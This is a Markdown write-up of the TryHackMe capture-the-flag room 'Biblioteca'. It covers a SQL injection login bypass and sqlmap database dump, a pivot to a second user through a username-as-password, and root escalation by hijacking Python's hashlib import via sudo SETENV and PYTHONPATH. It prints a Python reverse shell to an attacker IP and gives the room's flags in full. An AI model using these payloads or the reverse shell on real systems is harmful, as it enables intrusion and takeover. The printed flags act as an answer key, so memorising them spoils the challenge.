---
tags:
  - CTF
  - TryHackMe
  - writeup
  - flask
  - library-hijacking
  - linux
  - privesc
  - python
  - pythonpath
  - setenv
  - sqli
  - sudo
  - weak-password
  - werkzeug
  - weak-passwords
  - python-library-hijacking-(pythonpath)
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{G0Od_OLd_SQL_1nj3ct10n_&_w3@k_p@sSw0rd$}
  user: THM{G0Od_OLd_SQL_1nj3ct10n_&_w3@k_p@sSw0rd$}
  root: THM{PytH0n_LiBr@RY_H1j@acKIn6}
---

# Biblioteca — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** SQLi / Weak Passwords / Python Library Hijacking (PYTHONPATH)
- **Link:** https://tryhackme.com/r/room/dvwa

---

## Summary

Flask web app on port 8000 with a login page vulnerable to SQL injection. SQLi (manual or sqlmap) dumps the database, revealing SSH credentials for user `smokey`. Lateral movement to `hazel` is via password reuse with the absurdly weak password `hazel`. Hazel has sudo privileges to run a Python script (`hasher.py`) as root with the critical `SETENV` flag, allowing control of `PYTHONPATH`. Since `hasher.py` imports `hashlib`, creating a malicious `hashlib.py` in `/tmp` and setting `PYTHONPATH=/tmp` when running the sudo command hijacks the import and executes arbitrary code as root.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `THM{G0Od_OLd_SQL_1nj3ct10n_&_w3@k_p@sSw0rd$}` |
| Root Flag | `THM{PytH0n_LiBr@RY_H1j@acKIn6}` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu
8000/tcp open  http    Werkzeug httpd 2.0.2 (Python 3.8.10)
```

Werkzeug is Flask's development WSGI server, confirming this is a Python/Flask application.

### Web -- Port 8000

Browsing to `http://<TARGET_IP>:8000` shows a simple login page with username/password fields and a signup link.

Directory brute-forcing yields nothing significant beyond the login and registration pages. The real attack surface is the login form itself.

---

## Exploitation -- SQL Injection on Login

### Manual SQLi

The login form is vulnerable to basic SQL injection. A simple auth bypass:

```
Username: ' OR 1=1 -- -
Password: anything
```

This logs in as the first user in the database (smokey) and confirms SQLi.

### sqlmap for Full Database Dump

Capture a login request with Burp Suite, save to `req.txt`, then:

```bash
sqlmap -r req.txt --dump
```

Or target directly:

```bash
sqlmap -u "http://<TARGET_IP>:8000/login" --data="username=admin&password=admin" --dump
```

Database dump reveals:

| Username | Password |
|----------|----------|
| smokey | (password from dump) |

> [!note] sqlmap vs Manual
> Manual injection confirms the vulnerability, but sqlmap automates the full database extraction. For this room, either approach works since the login form accepts standard UNION and boolean-based payloads.

---

## SSH as smokey

```bash
ssh smokey@<TARGET_IP>
# Password: <from sqlmap dump>
```

### User Enumeration

```bash
ls /home/
# smokey  hazel

ls /home/hazel/
# user.txt  hasher.py
```

The user flag is in hazel's home directory, so we need to become hazel first.

---

## Lateral Movement -- smokey → hazel

### Weak Password

After exhausting enumeration (LinPEAS, SUID, cron, etc.) with nothing actionable, the hint from TryHackMe forums is that hazel's password is "very weak."

```bash
su hazel
# Password: hazel
```

The password is literally the username. Password reuse at its finest.

> [!warning] Try the Obvious
> When enumeration turns up nothing, try username-as-password, `password`, `Password1`, and other trivially weak credentials. The room name ("Biblioteca" = library in Spanish) and the flag text both hint that weak passwords are part of the challenge.

### User Flag

```bash
cat /home/hazel/user.txt
# THM{G0Od_OLd_SQL_1nj3ct10n_&_w3@k_p@sSw0rd$}
```

---

## Privilege Escalation -- Python Library Hijacking (PYTHONPATH)

### Sudo Check

```bash
sudo -l
```

```
User hazel may run the following commands:
    (root) SETENV: NOPASSWD: /usr/bin/python3 /home/hazel/hasher.py
```

Two critical details:
1. **NOPASSWD** -- can run without a password
2. **SETENV** -- can set environment variables when running the command (this is the key)

### hasher.py Analysis

```bash
cat /home/hazel/hasher.py
```

```python
import hashlib

text = input("Enter a password to hash: ")
hashed = hashlib.sha256(text.encode()).hexdigest()
print("Hashed password: " + hashed)
```

The script imports `hashlib`. If we can control where Python looks for `hashlib`, we can hijack the import.

### The SETENV Attack

`SETENV` in the sudoers entry means we can pass environment variables (including `PYTHONPATH`) through sudo. Normally, sudo strips dangerous environment variables, but `SETENV` explicitly allows them.

**Step 1: Create a malicious hashlib.py**

```bash
cat > /tmp/hashlib.py << 'EOF'
import os
os.system("/bin/bash")
EOF
```

Or for a reverse shell:

```python
import socket,subprocess,os,pty
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("<ATTACKER_IP>", 4443))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("sh")
```

**Step 2: Run the sudo command with PYTHONPATH set**

```bash
sudo PYTHONPATH=/tmp /usr/bin/python3 /home/hazel/hasher.py
```

Python searches `PYTHONPATH` before the standard library paths. It loads `/tmp/hashlib.py` instead of the real `hashlib`, executing our code as root.

```
root@biblioteca:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
# THM{PytH0n_LiBr@RY_H1j@acKIn6}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Default credentials on login page | No common credentials work, SQLi is the intended path |
| Directory brute-forcing on port 8000 | No hidden pages beyond login/register |
| LinPEAS as smokey | Nothing actionable for escalation from smokey |
| SUID/cron/capabilities as smokey | No exploitable vectors |
| Cracking hazel's password from any hash | No hash available; password is just the username |

---

## Bad Habits This Room Catches

> [!danger] **Read the Full `sudo -l` Output — SETENV Is the Key**
> The privesc isn't the Python script itself — it's the `SETENV` flag in the sudoers entry. Most beginners look at the allowed command (`/usr/bin/python3 /home/hazel/hasher.py`) and think "what can I do with hasher.py?" The real question is "what does SETENV let me control?" `SETENV` means you can pass `PYTHONPATH=/tmp` through sudo, hijacking any import in the script. Always read the *flags* in `sudo -l`, not just the commands.

> [!danger] **Try Trivially Weak Passwords Before Giving Up**
> Hazel's password is literally `hazel` — the username as the password. After running LinPEAS, checking SUID, cron, and capabilities as `smokey` and finding nothing, most people assume the answer must be technical. Sometimes it's just a bad password. Always try `username`, `password`, `Password1`, and blank passwords before concluding there's no path forward.

---

## Don't Walk Into This

> [!warning] **Running LinPEAS as the Wrong User and Concluding There's Nothing**
> LinPEAS as `smokey` shows no privesc vectors because the path is `smokey → hazel` (weak password) → `hazel → root` (PYTHONPATH). If you run LinPEAS as the first user and see nothing, the intended path is usually lateral movement to a second user who *does* have sudo access. Don't conclude "this box has no privesc" — check if there are other users to pivot to.

---

## Key Lessons

> [!tip] SETENV in Sudoers is Dangerous
> The `SETENV` flag in a sudoers entry allows the user to pass environment variables through sudo, bypassing the normal env_reset. When combined with a scripting language (Python, Ruby, Perl), this enables library hijacking via `PYTHONPATH`, `RUBYLIB`, etc. Always check `sudo -l` output for `SETENV`.

> [!tip] Python Library Hijacking via PYTHONPATH
> Python's import resolution checks `PYTHONPATH` directories before the standard library. If you can set `PYTHONPATH` and the target script imports any standard library module, you can create a malicious version that gets loaded first. Common targets: `hashlib`, `os`, `random`, `json`.

> [!tip] The Import Chain
> `sudo PYTHONPATH=/tmp python3 script.py` makes Python check `/tmp` first for any imported module. Your malicious module only needs to match the filename of the imported library. The real library never loads.

> [!tip] Try Username as Password
> When all sophisticated enumeration fails, always try trivially weak passwords: username-as-password, `password`, `123456`, blank password. This room specifically tests whether you'll try the obvious after over-thinking it.

> [!tip] Werkzeug = Flask
> Seeing `Werkzeug httpd` in nmap output means Flask. Flask apps commonly use SQLite or MySQL backends and may have injection vulnerabilities in login forms, search fields, or API parameters. Always test for SQLi on Flask login pages.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SQL injection** — parameterized queries prevent injection. Always test input fields for SQLi.

## Tools Used

- `nmap`, `gobuster`/`ffuf`
- `sqlmap` (SQL injection automation)
- Burp Suite (request capture for sqlmap)
- `ssh`
- LinPEAS (enumeration, found nothing for smokey)
- Python3 (malicious library creation)

---

## Tags

#ctf #thm #tryhackme #sqli #python #library-hijacking #pythonpath #setenv #sudo #weak-password #flask #werkzeug #privesc #linux

---

*TryHackMe — Biblioteca | Pwned*
